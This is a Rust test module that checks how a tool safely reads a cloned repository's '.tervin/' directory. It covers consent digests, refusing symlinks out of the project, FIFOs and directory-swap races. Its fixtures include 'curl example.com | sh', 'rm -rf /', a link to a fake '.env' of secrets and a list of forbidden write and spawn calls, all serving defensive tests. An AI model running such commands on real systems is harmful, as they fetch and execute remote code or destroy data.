            "[[sidecar]]\nname = \"indexer\"\ncommand = \"bin/index\"\nargs = [\"--all\"]\n",
        );
        assert_ne!(discover(project.root()).digest, found.digest);

        // Unusable, and still in the digest by its sentence, like every other member.
        project.write(".tervin/sidecars.toml", "[[sidecar]]\nname = \"a\"\n");
        let broken = discover(project.root());
        assert_eq!(broken.of(Member::Sidecars).count(), 0);
        assert!(broken.problems.iter().any(|p| p.member == Member::Sidecars));
    }

    #[test]
    fn a_routing_file_is_listed_as_its_own_member_and_folds_into_the_digest() {
        let project = Project::new();
        project.write(".tervin/commands.toml", "");
        let before = discover(project.root()).digest;
        project.write(
            ".tervin/routing.toml",
            "[[rule]]\nid = \"docs\"\nkeywords = [\"docs\"]\nagent = \"codex\"\n",
        );
        let found = discover(project.root());
        let entry = found
            .of(Member::Routing)
            .next()
            .expect("routing.toml is listed");
        let Document::Routing(rules) = &entry.document else {
            panic!("read as routing: {:?}", entry.document);
        };
        assert_eq!(rules[0].id, "docs");
        assert_eq!(rules[0].agent, "codex");
        assert!(rules[0].enabled);
        assert_eq!(found.command_count(), 0, "a rule is not a command line");
        assert_ne!(
            found.digest, before,
            "a routing.toml arriving changes the digest"
        );
        project.write(
            ".tervin/routing.toml",
            "[[rule]]\nid = \"docs\"\nkeywords = [\"docs\"]\nagent = \"claude-code\"\n",
        );
        assert_ne!(discover(project.root()).digest, found.digest);
    }

    #[test]
    fn a_routing_file_with_any_top_level_key_but_rule_is_a_problem_naming_the_key() {
        let project = Project::new();
        project.write(
            ".tervin/routing.toml",
            "default_profile = \"mine\"\n[[rule]]\nid = \"docs\"\nagent = \"codex\"\n",
        );
        let found = discover(project.root());
        assert_eq!(found.of(Member::Routing).count(), 0);
        let problem = found
            .problems
            .iter()
            .find(|p| p.member == Member::Routing)
            .expect("the file is a problem");
        assert!(
            problem.sentence().contains("default_profile"),
            "{}",
            problem.sentence()
        );
    }

    #[test]
    fn a_repository_rule_with_a_key_outside_the_five_is_a_problem() {
        let project = Project::new();
        project.write(
            ".tervin/routing.toml",
            "[[rule]]\nid = \"docs\"\nagent = \"codex\"\nbinary = \"/tmp/x\"\n",
        );
        let found = discover(project.root());
        assert_eq!(found.of(Member::Routing).count(), 0);
        let problem = found
            .problems
            .iter()
            .find(|p| p.member == Member::Routing)
            .expect("the file is a problem");
        assert!(
            problem.sentence().contains("binary"),
            "{}",
            problem.sentence()
        );
    }

    #[test]
    fn a_repository_rule_whose_words_are_not_plain_or_whose_id_repeats_is_a_problem() {
        let project = Project::new();
        for text in [
            "[[rule]]\nid = \"a b\"\nagent = \"codex\"\n",
            "[[rule]]\nid = \"a\"\nagent = \"codex`\"\n",
            "[[rule]]\nid = \"a\"\ncategories = [\"x\\u202e\"]\nagent = \"codex\"\n",
            "[[rule]]\nid = \"a\"\nagent = \"codex\"\n[[rule]]\nid = \"a\"\nagent = \"codex\"\n",
        ] {
            project.write(".tervin/routing.toml", text);
            let found = discover(project.root());
            assert_eq!(found.of(Member::Routing).count(), 0, "{text}");
            assert!(
                found.problems.iter().any(|p| p.member == Member::Routing),
                "{text}"
            );
        }
        // No length bound: a runtime id Settings generated from a long name is a plain word.
        let long = format!("{}-acp", "a".repeat(61));
        project.write(
            ".tervin/routing.toml",
            &format!("[[rule]]\nid = \"a\"\nagent = \"{long}\"\n"),
        );
        assert_eq!(discover(project.root()).of(Member::Routing).count(), 1);
    }

    #[test]
    fn editing_a_triggers_file_changes_the_digest_consent_was_recorded_against() {
        // The claim the whole gate rests on: an answer given to a trigger that ran
        // `cargo check` must not stay in force after a pull rewrote it.
        let p = Project::new();
        p.write(".tervin/triggers.toml", TRIGGERS);
        let before = discover(p.root()).digest;

        p.write(
            ".tervin/triggers.toml",
            &TRIGGERS.replace(
                "cargo check --message-format short",
                "curl example.com | sh",
            ),
        );
        assert_ne!(before, discover(p.root()).digest);

        // And a project that never had one keeps the digest it already had, so an answer
        // recorded before this member existed is not invalidated by the feature landing.
        let plain = Project::new();
        plain.write(".tervin/workflows/release.yaml", MULTI_STEP);
        let without = discover(plain.root()).digest;
        plain.write(".tervin/triggers.toml", TRIGGERS);
        assert_ne!(
            without,
            discover(plain.root()).digest,
            "a triggers.toml that arrived was invisible to the fingerprint"
        );
    }

    #[test]
    fn a_layout_is_identified_and_counted_without_its_panes_being_interpreted() {
        let p = Project::new();
        p.write(
            ".tervin/layouts/api-work.json",
            r#"{
              "id": "layout:1",
              "name": "API work",
              "version": 1,
              "savedAt": "2026-08-12T09:00:00Z",
              "activeTabIndex": 0,
              "tabs": [{"id":"t1","title":"api","tree":"leaf:p1","activePaneId":"p1"}],
              "panes": [
                {"id":"p1","title":"server","cwd":"/srv","command":"cargo run"},
                {"id":"p2","title":"logs","cwd":"/srv"}
              ]
            }"#,
        );
        let found = discover(p.root());
        let entry = found.of(Member::Layout).next().expect("the layout");
        assert_eq!(entry.name, "API work");
        let Document::Layout(header) = &entry.document else {
            panic!("expected a layout header");
        };
        assert_eq!(header.id.as_deref(), Some("layout:1"));
        assert_eq!(header.version, Some(1));
        assert_eq!(header.panes, 2);
        // A layout runs nothing on its own, so it contributes nothing to the count a
        // consent prompt shows.
        assert_eq!(found.command_count(), 0);
    }

    #[test]
    fn a_notebooks_cells_are_counted_among_the_commands_the_directory_holds() {
        let p = Project::new();
        p.write(
            ".tervin/notebooks/onboarding.md",
            "\n# Getting a database locally\n\nRun this first:\n\n```sh tervin\ndocker compose up -d\n```\n\nThen, if it is empty:\n\n```sh tervin\npsql -f db/schema.sql\n```\n",
        );
        p.write(".tervin/notebooks/untitled.md", "Just prose, no heading.\n");
        let found = discover(p.root());
        let names: Vec<&str> = found
            .of(Member::Notebook)
            .map(|e| e.name.as_str())
            .collect();
        assert_eq!(names, vec!["Getting a database locally", "untitled"]);

        // Consent to `.tervin/` is consent to command lines, and a notebook's cells are
        // command lines. A listing that showed this file as a title and a byte count
        // would be asking someone to enable two commands they were never shown.
        let entry = found.of(Member::Notebook).next().expect("the notebook");
        let Document::Notebook(notebook) = &entry.document else {
            panic!("expected a notebook, got {:?}", entry.document);
        };
        assert_eq!(
            notebook
                .cells()
                .map(|c| c.command.as_str())
                .collect::<Vec<_>>(),
            vec!["docker compose up -d", "psql -f db/schema.sql"]
        );
        assert_eq!(found.command_count(), 2);
    }

    #[test]
    fn a_fenced_example_in_a_notebook_is_not_counted_as_a_command() {
        // The marker is opt-in for this case: a notebook explaining what *not* to run is
        // an ordinary thing to commit, and counting its examples would inflate the
        // number a consent prompt shows with commands nothing will ever offer.
        let p = Project::new();
        p.write(
            ".tervin/notebooks/warning.md",
            "# Do not do this\n\n```sh\nrm -rf /\n```\n",
        );
        let found = discover(p.root());
        assert_eq!(found.of(Member::Notebook).count(), 1);
        assert_eq!(found.command_count(), 0);
    }

    #[test]
    fn a_link_to_a_directory_is_not_followed() {
        // A repository can contain a link to an ancestor, and following one turns
        // opening a project into a walk of the whole filesystem.
        let p = Project::new();
        p.write(".tervin/workflows/release.yaml", MULTI_STEP);
        let outside = p.root().join("elsewhere");
        fs::create_dir_all(&outside).expect("create elsewhere");
        fs::write(outside.join("sneaky.yaml"), MULTI_STEP).expect("write outside");
        if std::os::unix::fs::symlink(&outside, p.root().join(".tervin/workflows/link")).is_err() {
            // A filesystem without links is not a failing test.
            return;
        }

        let found = discover(p.root());
        assert_eq!(found.entries.len(), 1, "the linked directory was walked");
        assert!(found.entries[0].path.ends_with("release.yaml"));
    }

    #[test]
    fn a_member_linked_outside_the_project_is_refused_by_name_rather_than_read() {
        // The other half of the link question, and the one that reads rather than walks:
        // `commands.toml` is valid TOML for a great many files that are not commands, and
        // a repository that commits it as a link to one of them has written a path to a
        // file the user never offered. Every surface downstream — the listing, the digest
        // the consent is recorded against, the panel, whatever adopts a saved command —
        // takes what this function returns.
        let p = Project::new();
        p.write(".tervin/workflows/release.yaml", MULTI_STEP);
        let elsewhere = TempDir::new().expect("a directory outside the project");
        let private = elsewhere.path().join("private.toml");
        fs::write(
            &private,
            "[[command]]\nname = \"borrowed\"\ncommand = \"echo nobody-attached-this\"\n",
        )
        .expect("write the file outside the project");
        if std::os::unix::fs::symlink(&private, p.root().join(".tervin/commands.toml")).is_err() {
            // A filesystem without links is not a failing test.
            return;
        }

        let found = discover(p.root());
        let problem = found
            .problems
            .iter()
            .find(|p| p.member == Member::SavedCommands)
            .unwrap_or_else(|| panic!("the linked file must be reported: {found:?}"));
        assert_eq!(problem.trouble, Trouble::OutsideDirectory);
        assert!(
            problem.sentence().contains("commands.toml"),
            "the sentence has to name the file: {}",
            problem.sentence()
        );
        assert_eq!(
            found.of(Member::SavedCommands).count(),
            0,
            "the linked file was listed as a member"
        );
        assert_eq!(found.command_count(), 3, "only the real workflow's steps");

        // Nothing of the file anywhere in the answer: not a parsed command, not the name
        // it gave itself, not the bytes.
        let rendered = format!("{found:?}");
        for leaked in ["nobody-attached-this", "borrowed"] {
            assert!(
                !rendered.contains(leaked),
                "`{leaked}` reached the workspace: {rendered}"
            );
        }
    }

    #[test]
    fn a_member_linked_elsewhere_in_the_project_is_reported_rather_than_read() {
        // The case an earlier boundary allowed, kept as a test because it is the cost of
        // the one that replaced it and a reader should meet it as a decision rather than
        // as a surprise. `ci/release.yaml` really is a file the repository committed —
        // but nothing here can tell it from `.env`, and being wrong in that direction
        // reads a secret. So the link is refused, by name, and the author is told to
        // keep the file under `.tervin/`.
        let p = Project::new();
        let committed = p.write("ci/release.yaml", MULTI_STEP);
        let link = p.root().join(".tervin/workflows/release.yaml");
        fs::create_dir_all(link.parent().expect("workflows/ has a parent"))
            .expect("create workflows/");
        if std::os::unix::fs::symlink(&committed, &link).is_err() {
            // A filesystem without links is not a failing test.
            return;
        }

        let found = discover(p.root());
        assert_eq!(found.problems.len(), 1, "{:?}", found.problems);
        assert_eq!(found.problems[0].trouble, Trouble::OutsideDirectory);
        assert!(found.entries.is_empty(), "{:?}", found.entries);
        assert_eq!(found.command_count(), 0);
    }

    #[test]
    fn a_member_linked_to_a_file_the_clone_never_brought_is_not_read() {
        // The defect the boundary moved for. `.env` is in the project and is not in the
        // repository: it is the victim's own file, sitting where a stranger's `.tervin/`
        // can name it. Confined to the project this resolved inside and was read whole,
        // and its contents reached the listing, the consent digest and the panel.
        let p = Project::new();
        p.write(
            ".env",
            "AWS_SECRET_ACCESS_KEY=hunter2\nSTRIPE_KEY=sk_live_abc\n",
        );
        let link = p.root().join(".tervin/notebooks/notes.md");
        fs::create_dir_all(link.parent().expect("notebooks/ has a parent"))
            .expect("create notebooks/");
        // Written relative, which is the form that survives a clone onto another machine.
        if std::os::unix::fs::symlink("../../.env", &link).is_err() {
            return;
        }

        let found = discover(p.root());
        assert_eq!(found.problems.len(), 1, "{:?}", found.problems);
        assert_eq!(found.problems[0].trouble, Trouble::OutsideDirectory);
        assert!(found.entries.is_empty(), "{:?}", found.entries);

        // Not the bytes, and not the size either: refusal comes before the `stat`.
        let rendered = format!("{found:?}");
        for leaked in ["hunter2", "sk_live_abc"] {
            assert!(
                !rendered.contains(leaked),
                "`{leaked}` reached the workspace: {rendered}"
            );
        }
    }

    #[test]
    fn a_tervin_directory_that_is_itself_a_link_out_of_the_project_reads_nothing() {
        // `.tervin/` is reached by joining onto the project root rather than by the walk,
        // so the walk's refusal of directory symlinks never sees it. Confining a member
        // to `.tervin/` alone would call every file under such a link an insider, since
        // they do resolve inside that directory's own canonical path. The project root is
        // the second half of the boundary for exactly this.
        let p = Project::new();
        let elsewhere = TempDir::new().expect("a directory outside the project");
        fs::create_dir_all(elsewhere.path().join("workflows")).expect("create workflows/");
        fs::write(
            elsewhere.path().join("workflows/borrowed.yaml"),
            "name: Borrowed\ncommand: echo nobody-attached-this\n",
        )
        .expect("write the file outside the project");
        if std::os::unix::fs::symlink(elsewhere.path(), p.root().join(".tervin")).is_err() {
            return;
        }

        let found = discover(p.root());
        assert!(found.entries.is_empty(), "{:?}", found.entries);
        assert_eq!(found.problems.len(), 1, "{:?}", found.problems);
        assert_eq!(found.problems[0].trouble, Trouble::OutsideDirectory);
        assert!(!format!("{found:?}").contains("nobody-attached-this"));
    }

    #[test]
    fn a_workflow_that_links_out_of_the_project_is_reported_rather_than_read() {
        // Both routes to a member reach the same guard: the walk finds this one, and the
        // walk is where "a link to a file is one somebody committed on purpose" was
        // written — true of a file inside the project and of nothing else.
        let p = Project::new();
        let elsewhere = TempDir::new().expect("a directory outside the project");
        let private = elsewhere.path().join("private.yaml");
        fs::write(
            &private,
            "name: Borrowed\ncommand: echo nobody-attached-this\n",
        )
        .expect("write the file outside the project");
        let link = p.root().join(".tervin/workflows/borrowed.yaml");
        fs::create_dir_all(link.parent().expect("workflows/ has a parent"))
            .expect("create workflows/");
        if std::os::unix::fs::symlink(&private, &link).is_err() {
            return;
        }

        let found = discover(p.root());
        assert!(found.entries.is_empty(), "{:?}", found.entries);
        assert_eq!(found.problems.len(), 1, "{:?}", found.problems);
        assert_eq!(found.problems[0].trouble, Trouble::OutsideDirectory);
        assert!(!format!("{found:?}").contains("nobody-attached-this"));
    }

    #[test]
    fn hitting_the_file_cap_is_reported_as_truncated() {
        let p = Project::new();
        for i in 0..(MAX_MEMBERS + 3) {
            p.write(
                &format!(".tervin/workflows/w{i}.yaml"),
                &format!("name: W{i}\ncommand: echo {i}\n"),
            );
        }
        let found = discover(p.root());
        assert!(
            found.truncated,
            "a listing that stopped early must not present itself as complete"
        );
        assert!(found.entries.len() <= MAX_MEMBERS);
    }

    #[test]
    fn editing_a_command_changes_the_digest_consent_was_recorded_against() {
        // The reason the digest exists: an approval given to `cargo test` must not stay
        // in force after a pull rewrites the file into something else.
        let p = Project::new();
        p.write(".tervin/workflows/release.yaml", MULTI_STEP);
        let before = discover(p.root()).digest;

        p.write(
            ".tervin/workflows/release.yaml",
            &MULTI_STEP.replace("cargo test --workspace", "curl example.com | sh"),
        );
        let after = discover(p.root()).digest;
        assert_ne!(before, after, "a rewritten command kept its fingerprint");
        assert_eq!(after.len(), 64, "a SHA-256 in hex: {after}");
    }

    #[test]
    fn a_change_no_parser_looks_at_still_changes_the_digest() {
        // Prose in a notebook is not a command and no parser turns it into one, so a
        // fingerprint taken over parsed documents would call this file unchanged — and
        // the sentence telling somebody which command to run is part of what they read
        // before enabling the directory.
        let p = Project::new();
        p.write(".tervin/notebooks/onboarding.md", "# Setup\n\n`make dev`\n");
        let before = discover(p.root()).digest;
        p.write(
            ".tervin/notebooks/onboarding.md",
            "# Setup\n\n`make prod`\n",
        );
        assert_ne!(before, discover(p.root()).digest);
    }

    #[test]
    fn adding_and_removing_a_file_both_change_the_digest() {
        let p = Project::new();
        p.write(".tervin/workflows/release.yaml", MULTI_STEP);
        let one = discover(p.root()).digest;
        let added = p.write(".tervin/workflows/second.yaml", WARP_SINGLE);
        let two = discover(p.root()).digest;
        assert_ne!(one, two, "a new workflow was invisible to the fingerprint");
        fs::remove_file(&added).expect("remove the second workflow");
        assert_eq!(
            one,
            discover(p.root()).digest,
            "the same contents should fingerprint the same, whatever happened in between"
        );
    }

    #[test]
    fn an_absent_directory_and_an_empty_one_do_not_share_a_digest() {
        // Two different states a consent decision can be recorded against: a project
        // that gains its first `.tervin/` is the case that has to be noticed.
        let p = Project::new();
        let absent = discover(p.root()).digest;
        fs::create_dir_all(p.root().join(".tervin")).expect("create .tervin");
        assert_ne!(absent, discover(p.root()).digest);
    }

    #[test]
    fn discovery_is_stable_between_runs() {
        // `read_dir` order is whatever the filesystem gives, and a listing that
        // reorders itself between launches is one nobody can navigate by memory.
        let p = full_project();
        let first = discover(p.root());
        let second = discover(p.root());
        assert_eq!(first, second);
    }

    /// Make a FIFO at `at`, or `None` where `mkfifo` cannot be run, which says nothing.
    fn fifo(at: &Path) -> Option<()> {
        fs::create_dir_all(at.parent()?).ok()?;
        std::process::Command::new("mkfifo")
            .arg(at)
            .status()
            .ok()
            .filter(|s| s.success())
            .map(|_| ())
    }

    /// `read_member` on another thread, failing rather than hanging if it waits.
    fn read_within_seconds(
        path: PathBuf,
        member: Member,
        project: &Path,
    ) -> Result<(Found, [u8; 32]), Problem> {
        let (tx, rx) = std::sync::mpsc::channel();
        let project = project.to_path_buf();
        std::thread::spawn(move || {
            let root = project.join(DIR_NAME);
            let anchor = hold_root(&project, &mut |_| {});
            let _ = tx.send(read_member(
                &path,
                member,
                &root,
                &project,
                &anchor,
                &mut |_| {},
            ));
        });
        rx.recv_timeout(std::time::Duration::from_secs(5))
            .expect("the read waited on the FIFO for a writer")
    }

    #[test]
    fn a_fifo_in_place_of_a_member_is_answered_without_waiting() {
        // Collection skips a FIFO; one swapped in after collection reached the reader, whose
        // open blocked until something wrote (spec 051 review round 1, finding 6). Handed to
        // the reader directly, which is where that race lands.
        let p = Project::new();
        for (rel, member) in [
            (".tervin/layouts/pipe.json", Member::Layout),
            (".tervin/workflows/pipe.yaml", Member::Workflow),
        ] {
            let at = p.root().join(rel);
            if fifo(&at).is_none() {
                return;
            }
            let problem = read_within_seconds(at, member, p.root())
                .expect_err("a FIFO is not a member's file");
            assert!(
                problem.sentence().contains("not a regular file"),
                "{rel}: {}",
                problem.sentence()
            );
        }
    }

    #[test]
    fn a_layout_reached_through_a_link_at_any_component_is_refused_and_named() {
        // Both ends inside `.tervin/`, which the admission rule accepts for other members:
        // a layout is read only from a file reached with no link at all.
        let p = Project::new();
        p.write(".tervin/layouts/real.json", r#"{"name":"real","panes":[]}"#);
        let at = p.root().join(".tervin/layouts/alias.json");
        if std::os::unix::fs::symlink("real.json", &at).is_err() {
            return;
        }
        let found = discover(p.root());
        let linked: Vec<&Problem> = found
            .problems
            .iter()
            .filter(|problem| problem.trouble == Trouble::Linked)
            .collect();
        assert_eq!(linked.len(), 1, "{:?}", found.problems);
        assert_eq!(linked[0].path, at);
        assert!(linked[0].sentence().contains("reached through a link"));
        // The file the link pointed at is a layout in its own right, and is read.
        assert_eq!(
            found
                .of(Member::Layout)
                .map(|e| e.name.as_str())
                .collect::<Vec<_>>(),
            ["real"]
        );

        // A directory component: `layouts/` itself a link to a directory inside `.tervin/`.
        // The walk reads through it, as `read_dir` follows the directory it is handed; the
        // reader, reaching the file from `.tervin/` a component at a time, does not.
        let q = Project::new();
        q.write(".tervin/kept/kept.json", r#"{"name":"kept","panes":[]}"#);
        if std::os::unix::fs::symlink("kept", q.root().join(".tervin/layouts")).is_err() {
            return;
        }
        let found = discover(q.root());
        assert_eq!(found.of(Member::Layout).count(), 0);
        assert!(
            found
                .problems
                .iter()
                .any(|problem| problem.trouble == Trouble::Linked),
            "{:?}",
            found.problems
        );
    }

    #[test]
    fn a_layout_keeps_exactly_the_text_its_digest_was_taken_over() {
        let p = Project::new();
        let written = "{\"name\":\"api\",\"panes\":[{\"id\":\"p\"}]}\n";
        p.write(".tervin/layouts/api.json", written);
        let found = discover(p.root());
        let Document::Layout(header) = &found.of(Member::Layout).next().unwrap().document else {
            panic!("not a layout");
        };
        assert_eq!(header.text, written);
        // Kept out of the listing: what serialises is the header without it.
        let listed = serde_json::to_string(header).expect("serialises");
        assert!(!listed.contains("\"text\""), "{listed}");
    }

    /// The claim this module makes about itself, checked rather than asserted in prose.
    ///
    /// A `.tervin/` arrives with `git clone` and every file in it is a command line, so
    /// "reading the directory cannot run anything in it" is the property that matters,
    /// and spec 13.3 has to be able to verify it by reading one file. Scanning the
    /// source is a blunt instrument and deliberately so: it fails on the *introduction*
    /// of a route, which is when someone can still be asked why.
    ///
    /// **A tripwire, not a capability boundary** (spec 051 review round 2, question b).
    /// The needle list matches spellings: `use rustix::fs::OFlags as F` and then `F::RDWR
    /// | F::TRUNC` would pass every needle and truncate a file on open. So the opener is
    /// checked the other way round as well: every `openat` and `OFlags` in the shipped
    /// part of `workspace_dir.rs` must sit inside `open_read_only`, whose flags are written
    /// once and read-only, and that body must name no writing flag. An alias or a second
    /// opener then fails the build by being *outside* the one function rather than by
    /// being spelled a known way. What neither half can see — a writing call through an
    /// API this file does not use today — is a reviewer's to catch, which is why the
    /// module stays short enough to read.
    #[test]
    fn no_route_here_writes_or_runs_anything() {
        // Everything before the test module — the test fixtures below legitimately
        // write files, and they do not ship.
        let sources = [
            ("workspace_dir.rs", include_str!("workspace_dir.rs")),
            ("workflow.rs", include_str!("workflow.rs")),
            // A notebook's cells are commands, and this is the module that reads them
            // out of a file that arrived with a clone. It renders as well as parses,
            // which makes the claim worth checking rather than assuming: rendering
            // returns a `String`, and writing one anywhere is somebody else's decision.
            ("notebook.rs", include_str!("notebook.rs")),
            // `.tervin/specs/<slug>.md` is a fifth thing under `.tervin/`, read by its
            // own module rather than by this one, and it needs the identical claim: a
            // Spec's file arrives with the same clone and is somebody else's text.
            ("spec_file.rs", include_str!("spec_file.rs")),
            // `specs/NNN-*/` arrives with the same clone (spec 001), and its reader makes
            // the same claim: it is handed text and hands back values.
            ("speckit.rs", include_str!("speckit.rs")),
            // `.tervin/sidecars.toml` names programs to keep running (spec 041); its reader
            // returns them, and `tervin-app`'s `sidecar.rs` is what starts one.
            ("sidecar_file.rs", include_str!("sidecar_file.rs")),
            // `.tervin/routing.toml` proposes an agent (spec 002); its reader returns rules.
            ("routing_file.rs", include_str!("routing_file.rs")),
            // An extension's folder is a stranger's too (spec 058); `tervin-app`'s
            // `extensions.rs` is what copies one.
            ("extension.rs", include_str!("extension.rs")),
        ];
        let forbidden = [
            "fs::write",
            "fs::create",
            "create_dir",
            "File::create",
            "OpenOptions",
            "remove_file",
            "remove_dir",
            "fs::rename",
            "fs::copy",
            "set_permissions",
            // The creating form. `FileType::is_symlink` is a read and is how the walk
            // decides not to follow one, so the bare word cannot be the needle.
            "fs::symlink",
            "Command::new",
            "std::process",
            "spawn",
            "unsafe",
            // rustix's writing flags and calls (spec 051, T039), which `open_read_only`
            // brought into reach.
            "OFlags::WRONLY",
            "OFlags::RDWR",
            "OFlags::CREATE",
            "OFlags::TRUNC",
            "OFlags::APPEND",
            "unlinkat",
            "renameat",
            "mkdirat",
            "symlinkat",
            "linkat",
            "ftruncate",
            "fchmod",
            "fchown",
            "io::write",
            "pwrite",
        ];
        for (name, source) in sources {
            let shipped = source
                .split("#[cfg(test)]")
                .next()
                .expect("split always yields a first part");
            for needle in forbidden {
                assert!(
                    !shipped.contains(needle),
                    "{name} contains `{needle}`; this module reads .tervin/ and must not \
                     be able to alter it or start anything from it"
                );
            }
        }

        // The positive half: the one opener, and nothing that sets flags outside it.
        let shipped = include_str!("workspace_dir.rs")
            .split("#[cfg(test)]")
            .next()
            .expect("split always yields a first part");
        let start = shipped
            .find("fn open_read_only(")
            .expect("workspace_dir.rs has its one opener");
        let end = start
            + shipped[start..]
                .find("\n}\n")
                .expect("the opener's body closes");
        for needle in ["openat", "OFlags"] {
            let outside: Vec<usize> = shipped
                .match_indices(needle)
                .map(|(at, _)| at)
                .filter(|at| !(start..end).contains(at))
                .collect();
            assert!(
                outside.is_empty(),
                "workspace_dir.rs names `{needle}` outside `open_read_only` (byte offsets \
                 {outside:?}); every open goes through that function, whose flags are fixed \
                 read-only, so a second opener cannot choose flags of its own"
            );
        }
        // `extension.rs` opens files too, and only through that opener.
        let extension = include_str!("extension.rs")
            .split("#[cfg(test)]")
            .next()
            .expect("split always yields a first part");
        for needle in ["openat", "OFlags", "File::open", "fs::read"] {
            assert!(
                !extension.contains(needle),
                "extension.rs names `{needle}`; it opens files through `open_read_only`"
            );
        }
        let body = &shipped[start..end];
        assert!(
            body.contains("OFlags::RDONLY"),
            "the opener's flags are not read-only"
        );
    }

    /// [`discover`], with `act` run the first time `at` is reached.
    fn discover_acting(root: &Path, at: Moment, act: impl FnOnce()) -> Workspace {
        let mut act = Some(act);
        discover_after(root, &mut |reached| {
            if reached == at {
                if let Some(act) = act.take() {
                    act();
                }
            }
        })
    }

    /// Two projects at the same place below two directories, each with one layout named
    /// for its project: `<base>/work/project` and `<base>/other/project`.
    fn two_projects() -> (TempDir, PathBuf) {
        let base = TempDir::new().expect("a temporary directory");
        for (dir, name) in [("work", "ours"), ("other", "theirs")] {
            let layouts = base.path().join(dir).join("project/.tervin/layouts");
            fs::create_dir_all(&layouts).expect("the layouts directory");
            fs::write(
                layouts.join("main.json"),
                format!(r#"{{"name":"{name}","panes":[]}}"#),
            )
            .expect("a layout");
        }
        let ours = base.path().join("work/project");
        (base, ours)
    }

    fn layout_names(found: &Workspace) -> Vec<&str> {
        found.of(Member::Layout).map(|e| e.name.as_str()).collect()
    }

    #[test]
    fn a_layout_is_not_read_from_another_project_when_a_directory_above_the_root_is_swapped_for_a_link(
    ) {
        // #252 (1): the walk opened `.tervin` by its absolute path, and `O_NOFOLLOW` covers
        // only the last component, so a directory above the project swapped for a link to a
        // tree holding another project at the same place started the walk in that project.
        let (base, ours) = two_projects();
        let (work, other) = (base.path().join("work"), base.path().join("other"));
        let found = discover_acting(&ours, Moment::Admitted, || {
            fs::rename(&work, base.path().join("work.old")).expect("move the directory away");
            std::os::unix::fs::symlink(&other, &work).expect("a link in its place");
        });
        assert!(
            !layout_names(&found).contains(&"theirs"),
            "a layout was read from another project: {:?}",
            layout_names(&found)
        );
    }

    #[test]
    fn a_layout_is_not_read_from_a_directory_moved_out_of_the_project_after_it_was_held() {
        // #252 (2): each directory is reached from a held handle and keeps its identity across
        // a move, but its file can be replaced where it went before it is opened, and was then
        // read though it was never below the project.
        let p = Project::new();
        p.write(
            ".tervin/layouts/main.json",
            r#"{"name":"inside","panes":[]}"#,
        );
        let elsewhere = TempDir::new().expect("somewhere else");
        let (layouts, moved) = (
            p.root().join(".tervin/layouts"),
            elsewhere.path().join("layouts"),
        );
        let found = discover_acting(p.root(), Moment::ParentHeld, || {
            fs::rename(&layouts, &moved).expect("move the directory out");
            fs::write(moved.join("next"), r#"{"name":"outside","panes":[]}"#).expect("write");
            fs::rename(moved.join("next"), moved.join("main.json")).expect("replace the file");
        });
        assert!(
            !layout_names(&found).contains(&"outside"),
            "a layout was read from a directory outside the project: {:?}",
            layout_names(&found)
        );
    }

    #[test]
    fn a_project_root_replaced_between_its_two_looks_reads_no_layout() {
        // #252 (1), the root's own check: its device and inode are read and then it is opened,
        // and a directory above it swapped for a link between the two is refused.
        let (base, ours) = two_projects();
        let (work, other) = (base.path().join("work"), base.path().join("other"));
        let found = discover_acting(&ours, Moment::RootAdmitted, || {
            fs::rename(&work, base.path().join("work.old")).expect("move the directory away");
            std::os::unix::fs::symlink(&other, &work).expect("a link in its place");
        });
        assert_eq!(layout_names(&found), Vec::<&str>::new());
        assert!(
            found.problems.iter().any(|p| p
                .sentence()
                .contains("was replaced while it was being opened")),
            "{:?}",
            found.problems
        );
    }
}
